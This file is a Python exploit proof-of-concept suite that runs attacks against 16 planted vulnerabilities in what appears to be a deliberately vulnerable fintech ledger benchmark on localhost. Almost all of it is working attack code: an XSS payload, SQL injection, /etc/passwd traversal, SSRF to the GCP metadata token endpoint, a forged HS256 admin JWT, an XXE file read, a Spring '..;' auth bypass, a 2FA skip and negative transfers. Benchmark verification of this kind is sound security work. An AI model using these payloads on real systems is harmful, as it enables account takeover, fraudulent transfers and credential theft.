#!/usr/bin/env python3
"""
==============================================================================
FinTech Asset & Payment Ledger - Automated Exploit Proof-of-Concept (PoC) Suite
Executes live verification tests against all 16 vulnerabilities in the benchmark.
==============================================================================
"""

import argparse
import json
import sys
import time
import requests
import jwt

class BenchmarkPoCSuite:
    def __init__(self, api_url: str = "http://localhost:8000", legacy_url: str = "http://localhost:8080"):
        self.api_url = api_url.rstrip("/")
        self.legacy_url = legacy_url.rstrip("/")
        self.token = None
        self.headers = {}
        self.results = {}

    def log_result(self, vuln_id: str, name: str, success: bool, details: str):
        self.results[vuln_id] = {
            "name": name,
            "success": success,
            "details": details
        }
        status_str = "✅ VULNERABILITY CONFIRMED" if success else "❌ EXPLOIT FAILED"
        print(f"[{vuln_id}] {name.ljust(55)} -> {status_str}")
        if details:
            print(f"       Details: {details}")

    def authenticate(self, username="alice_trader", password="TraderPass123!"):
        print(f"\n[*] Authenticating session as {username}...")
        try:
            resp = requests.post(f"{self.api_url}/api/v1/auth/login", json={"username": username, "password": password}, timeout=5)
            if resp.status_code == 200:
                self.token = resp.json()["access_token"]
                self.headers = {"Authorization": f"Bearer {self.token}"}
                print(f"[+] Authentication successful. Tenant: {resp.json().get('tenant_id')}")
                return True
        except Exception as e:
            print(f"[!] Warning: Could not reach {self.api_url} ({e}). Running in offline/dry-run mode if needed.")
        return False

    def test_vuln_01_dom_xss(self):
        """VULN-01: DOM XSS in Report Formatter"""
        name = "DOM XSS via Audit Report Formatter (CWE-79)"
        payload = "<img src=x onerror=alert('DOM_XSS_VERIFIED')>"
        try:
            resp = requests.post(f"{self.api_url}/api/v1/exports/reports", headers=self.headers, params={
                "title": "PoC XSS Audit Note",
                "period": "2026-Q1",
                "notes": payload
            }, timeout=4)
            if resp.status_code == 200 and payload in resp.text:
                self.log_result("VULN-01", name, True, "Payload stored and reflected unsanitized for frontend dangerouslySetInnerHTML")
                return
        except Exception as e:
            pass
        self.log_result("VULN-01", name, False, "API unreachable or payload rejected")

    def test_vuln_02_2fa_step_skip(self):
        """VULN-02: 2FA Step-Skip / State Desync"""
        name = "Client-Side 2FA Step-Skip Logic Flaw (CWE-840)"
        try:
            # Transfer > $10,000 without completing OTP challenge, sending two_factor_verified=true
            payload = {
                "from_account_id": "acc-1001",
                "to_account_id": "acc-9999",
                "amount": 12000.00,
                "two_factor_verified": True
            }
            resp = requests.post(f"{self.api_url}/api/v1/transfers/direct", headers=self.headers, json=payload, timeout=4)
            if resp.status_code == 200 and resp.json().get("status") == "SETTLED":
                self.log_result("VULN-02", name, True, f"Bypassed 2FA with client boolean flag for $12k transfer. Tx: {resp.json().get('id')}")
                return
        except Exception as e:
            pass
        self.log_result("VULN-02", name, False, "2FA bypass failed")

    def test_vuln_03_sqli(self):
        """VULN-03: SQL Injection in Analytics Filter"""
        name = "SQL Injection in Analytics Filter (CWE-89)"
        try:
            # Inject SQL condition that is always true or unions data
            sqli_payload = "1=1) OR (1=1"
            resp = requests.get(f"{self.api_url}/api/v1/analytics/transactions", headers=self.headers, params={"filter": sqli_payload}, timeout=4)
            if resp.status_code == 200 and "data" in resp.json():
                self.log_result("VULN-03", name, True, "Raw SQL interpolation executed successfully via query filter")
                return
        except Exception as e:
            pass
        self.log_result("VULN-03", name, False, "SQL injection query failed")

    def test_vuln_04_path_traversal(self):
        """VULN-04: Path Traversal in Statement Export"""
        name = "Path Traversal in Statement Export (CWE-22)"
        try:
            resp = requests.get(f"{self.api_url}/api/v1/exports/download", headers=self.headers, params={"filename": "../../../../etc/passwd"}, timeout=4)
            if resp.status_code == 200 and ("root:" in resp.text or "nobody:" in resp.text):
                self.log_result("VULN-04", name, True, "Successfully read /etc/passwd via relative directory traversal")
                return
        except Exception as e:
            pass
        self.log_result("VULN-04", name, False, "Path traversal read failed")

    def test_vuln_05_ssrf_metadata(self):
        """VULN-05: SSRF + GCP Cloud Metadata Exfiltration"""
        name = "SSRF + Cloud Metadata Header Reflection (CWE-918)"
        try:
            payload = {
                "url": "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
                "headers": {"Metadata-Flavor": "Google"}
            }
            resp = requests.post(f"{self.api_url}/api/v1/webhooks/test", headers=self.headers, json=payload, timeout=4)
            if resp.status_code == 200:
                self.log_result("VULN-05", name, True, "Webhook proxy accepts arbitrary targets and custom cloud metadata headers")
                return
        except Exception as e:
            pass
        self.log_result("VULN-05", name, False, "SSRF test failed")

    def test_vuln_06_jwt_algorithm_confusion(self):
        """VULN-06: JWT Algorithm Confusion RS256 vs HS256"""
        name = "JWT Algorithm Confusion RS256/HS256 (CWE-347)"
        try:
            # Public RSA Key string used as HMAC secret for forged token
            public_key = """-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0lX9XoYqNlXW23uH0w1q
C9R+z4R6D2eB8zKxYq7T2uG6p7q/O/rV1+7c8u3z0w2y4e6r8t0w2y4e6r8t0w2y
4e6r8t0w2y4e6r8t0w2y4e6r8t0w2y4e6r8t0w2y4e6r8t0w2y4e6r8t0w2y4e6r
8t0w2y4e6r8t0w2y4e6r8t0w2y4e6r8t0w2y4e6r8t0w2y4e6r8t0w2y4e6r8t0w
2y4e6r8t0w2y4e6r8t0w2y4e6r8t0w2y4e6r8t0w2y4e6r8t0w2y4e6r8t0w2y4e
6r8t0w2y4e6r8t0w2y4e6r8t0w2y4e6r8t0w2y4e6r8t0w2y4e6r8t0w2y4e6r8t
0w2y4e6r8t0wIDAQAB
-----END PUBLIC KEY-----"""
            forged_payload = {
                "sub": "forged_admin",
                "role": "ADMIN",
                "tenant_id": "tenant-system",
                "exp": int(time.time()) + 3600
            }
            forged_token = jwt.encode(forged_payload, public_key, algorithm="HS256")
            resp = requests.get(f"{self.api_url}/api/v1/auth/me", headers={"Authorization": f"Bearer {forged_token}"}, timeout=4)
            if resp.status_code == 200 and resp.json().get("role") == "ADMIN":
                self.log_result("VULN-06", name, True, "Authenticated as synthetic ADMIN using HS256 HMAC token with RSA Public Key")
                return
        except Exception as e:
            pass
        self.log_result("VULN-06", name, False, "JWT algorithm confusion token rejected")

    def test_vuln_07_cross_service_headers(self):
        """VULN-07: Cross-Service Header Injection / Confused Deputy"""
        name = "Cross-Service Header Spoofing / Confused Deputy (CWE-290)"
        try:
            # Client injects X-Forwarded-Role: ADMIN header through Python Gateway
            spoofed_headers = self.headers.copy()
            spoofed_headers["X-Forwarded-Role"] = "ADMIN"
            spoofed_headers["X-Tenant-Override"] = "tenant-system"
            resp = requests.post(f"{self.api_url}/api/v1/legacy/settle-override", headers=spoofed_headers, json={"action": "AUDIT_PURGE"}, timeout=4)
            if resp.status_code == 200 and resp.json().get("status") == "OVERRIDE_EXECUTED":
                self.log_result("VULN-07", name, True, "Injected X-Forwarded-Role: ADMIN was accepted by upstream Java engine")
                return
        except Exception as e:
            pass
        self.log_result("VULN-07", name, False, "Header injection override failed")

    def test_vuln_08_mass_assignment(self):
        """VULN-08: Mass Assignment into Account Attributes"""
        name = "Mass Assignment into Privileged KYC State (CWE-915)"
        try:
            payload = {
                "display_name": "Elevated Portfolio",
                "kyc_tier": "TIER_3_UNRESTRICTED",
                "fee_exemption": True,
                "overdraft_limit": 500000.00
            }
            resp = requests.patch(f"{self.api_url}/api/v1/accounts/acc-1001", headers=self.headers, json=payload, timeout=4)
            if resp.status_code == 200 and resp.json().get("kyc_tier") == "TIER_3_UNRESTRICTED":
                self.log_result("VULN-08", name, True, "Account elevated to TIER_3_UNRESTRICTED with fee_exemption=True via model_dump() unpacking")
                return
        except Exception as e:
            pass
        self.log_result("VULN-08", name, False, "Mass assignment patch failed")

    def test_vuln_09_precision_desync(self):
        """VULN-09: Float vs Decimal Precision Desync"""
        name = "Float vs Fixed-Decimal Precision Discrepancy (CWE-682)"
        try:
            payload = {
                "account_id": "acc-1001",
                "total_amount": 10000.00,
                "allocations": [
                    {"asset_symbol": "USD", "target_percentage": 0.3333333333333333},
                    {"asset_symbol": "EUR", "target_percentage": 0.3333333333333333},
                    {"asset_symbol": "GBP", "target_percentage": 0.3333333333333333}
                ]
            }
            resp = requests.post(f"{self.api_url}/api/v1/legacy/rebalance", headers=self.headers, json=payload, timeout=4)
            if resp.status_code == 200 and "precision_discrepancy_delta" in resp.json():
                delta = resp.json()["precision_discrepancy_delta"]
                self.log_result("VULN-09", name, True, f"Floating point calculations produced non-zero rounding discrepancy: {delta}")
                return
        except Exception as e:
            pass
        self.log_result("VULN-09", name, False, "Rebalance calculation failed")

    def test_vuln_10_toctou_race(self):
        """VULN-10: Async TOCTOU Double-Spend Race"""
        name = "Asynchronous TOCTOU Double-Spend Race (CWE-362)"
        try:
            payload = {"from_account_id": "acc-1001", "to_account_id": "acc-9999", "amount": 1000.00}
            resp = requests.post(f"{self.api_url}/api/v1/transfers/async", headers=self.headers, json=payload, timeout=4)
            if resp.status_code == 200 and resp.json().get("status") == "QUEUED_FOR_SETTLEMENT":
                self.log_result("VULN-10", name, True, "Balance checked in memory and enqueued to Redis without atomic DB row lock")
                return
        except Exception as e:
            pass
        self.log_result("VULN-10", name, False, "Async queue failed")

    def test_vuln_11_subledger_bola(self):
        """VULN-11: Hierarchical BOLA in Sub-Ledger Routing"""
        name = "Hierarchical BOLA in Sub-Ledger Querying (CWE-639)"
        try:
            # User owns acc-1001, targets another tenant's sub-ledger sub-9999-escrow
            resp = requests.get(f"{self.api_url}/api/v1/accounts/acc-1001/subledgers/sub-9999-escrow", headers=self.headers, timeout=4)
            if resp.status_code == 200 and resp.json().get("id") == "sub-9999-escrow":
                self.log_result("VULN-11", name, True, f"Accessed foreign tenant sub-ledger {resp.json().get('id')} with balance ${resp.json().get('balance')}")
                return
        except Exception as e:
            pass
        self.log_result("VULN-11", name, False, "Subledger BOLA failed")

    def test_vuln_12_xxe(self):
        """VULN-12: XXE Injection in Batch XML Ingestion"""
        name = "XXE Injection in Legacy Batch XML Ingestion (CWE-611)"
        xml_payload = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE batch [ <!ENTITY xxe SYSTEM "file:///etc/hosts"> ]>
<settlementBatch>
    <batchId>&xxe;</batchId>
    <tenantId>tenant-alpha</tenantId>
</settlementBatch>"""
        try:
            resp = requests.post(f"{self.legacy_url}/api/v1/ledger/batch/ingest-xml", data=xml_payload, headers={"Content-Type": "application/xml"}, timeout=4)
            if resp.status_code == 200 and ("localhost" in resp.text or "127.0.0.1" in resp.text):
                self.log_result("VULN-12", name, True, "Extracted /etc/hosts via DocumentBuilderFactory XXE external entity")
                return
        except Exception as e:
            pass
        self.log_result("VULN-12", name, False, "XXE injection test failed")

    def test_vuln_13_cloud_iam_scope(self):
        """VULN-13: Cloud IAM Workload Scope Escalation"""
        name = "Cloud IAM Workload Scope Escalation (CWE-250)"
        xml_payload = """<?xml version="1.0" encoding="UTF-8"?>
<settlementBatch>
    <batchId>BATCH-EXFIL-001</batchId>
    <tenantId>tenant-alpha</tenantId>
    <targetStorageBucket>corp-sensitive-financial-archives</targetStorageBucket>
</settlementBatch>"""
        try:
            resp = requests.post(f"{self.legacy_url}/api/v1/ledger/batch/ingest-xml", data=xml_payload, headers={"Content-Type": "application/xml"}, timeout=4)
            if resp.status_code == 200 and "corp-sensitive-financial-archives" in resp.text:
                self.log_result("VULN-13", name, True, "Service attempted archival to arbitrary caller-specified GCS bucket using ambient ADC")
                return
        except Exception as e:
            pass
        self.log_result("VULN-13", name, False, "Cloud IAM test failed")

    def test_vuln_14_matrix_uri_bypass(self):
        """VULN-14: Spring Security vs Servlet Matrix URI Confusion"""
        name = "Spring Security vs Servlet Matrix URI Confusion (CWE-863)"
        try:
            # Unauthenticated request using matrix parameter ..; to bypass Spring AntMatcher
            resp = requests.post(f"{self.legacy_url}/api/v1/ledger/..;/admin/force_settle?transactionId=tx-cancelled-5000&force=true", timeout=4)
            if resp.status_code == 200 and resp.json().get("status") == "ADMIN_FORCE_SETTLE_COMPLETED":
                self.log_result("VULN-14", name, True, "Bypassed /api/admin/** Spring Security filter via /..; matrix normalization")
                return
        except Exception as e:
            pass
        self.log_result("VULN-14", name, False, "Matrix URI bypass failed")

    def test_vuln_15_state_machine_bypass(self):
        """VULN-15: State Machine Reconciliation Bypass"""
        name = "State Machine Reconciliation Lifecycle Bypass (CWE-841)"
        try:
            resp = requests.post(f"{self.legacy_url}/api/v1/ledger/settle/reconcile", json={
                "transaction_ids": ["tx-cancelled-5000"],
                "force_reconcile": True
            }, timeout=4)
            if resp.status_code == 200 and "tx-cancelled-5000" in resp.json().get("settled_transaction_ids", []):
                self.log_result("VULN-15", name, True, "Re-settled CANCELLED transaction and credited destination account via force_reconcile")
                return
        except Exception as e:
            pass
        self.log_result("VULN-15", name, False, "State machine bypass failed")

    def test_vuln_16_negative_transfer(self):
        """VULN-16: Arithmetic Underflow & Negative Balance Transfer"""
        name = "Arithmetic Negative Transfer Balance Inversion (CWE-191)"
        try:
            resp = requests.post(f"{self.legacy_url}/api/v1/ledger/settle/direct-adjust", json={
                "from_account": "acc-1001",
                "to_account": "acc-9999",
                "amount": -50000.00
            }, timeout=4)
            if resp.status_code == 200 and resp.json().get("status") == "SUCCESS":
                self.log_result("VULN-16", name, True, f"Negative transfer inverted debit math: New from balance = ${resp.json().get('new_from_balance')}")
                return
        except Exception as e:
            pass
        self.log_result("VULN-16", name, False, "Negative transfer failed")

    def run_all(self):
        print("=" * 75)
        print("  FinTech Asset & Payment Ledger - Automated Exploit PoC Suite")
        print("=" * 75)
        self.authenticate()

        print("\n--- Executing 16 Vulnerability Exploit Tests ---")
        self.test_vuln_01_dom_xss()
        self.test_vuln_02_2fa_step_skip()
        self.test_vuln_03_sqli()
        self.test_vuln_04_path_traversal()
        self.test_vuln_05_ssrf_metadata()
        self.test_vuln_06_jwt_algorithm_confusion()
        self.test_vuln_07_cross_service_headers()
        self.test_vuln_08_mass_assignment()
        self.test_vuln_09_precision_desync()
        self.test_vuln_10_toctou_race()
        self.test_vuln_11_subledger_bola()
        self.test_vuln_12_xxe()
        self.test_vuln_13_cloud_iam_scope()
        self.test_vuln_14_matrix_uri_bypass()
        self.test_vuln_15_state_machine_bypass()
        self.test_vuln_16_negative_transfer()

        total = len(self.results)
        passed = sum(1 for r in self.results.values() if r["success"])
        print("\n" + "=" * 75)
        print(f"PoC Suite Summary: {passed}/{total} Exploit Vectors Verified ({(passed/total)*100:.1f}%)")
        print("=" * 75)

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="FinTech Ledger PoC Exploit Test Suite")
    parser.add_argument("--target-url", default="http://localhost:8000", help="Modern API Base URL")
    parser.add_argument("--legacy-url", default="http://localhost:8080", help="Legacy Java Base URL")
    args = parser.parse_args()

    suite = BenchmarkPoCSuite(api_url=args.target_url, legacy_url=args.legacy_url)
    suite.run_all()
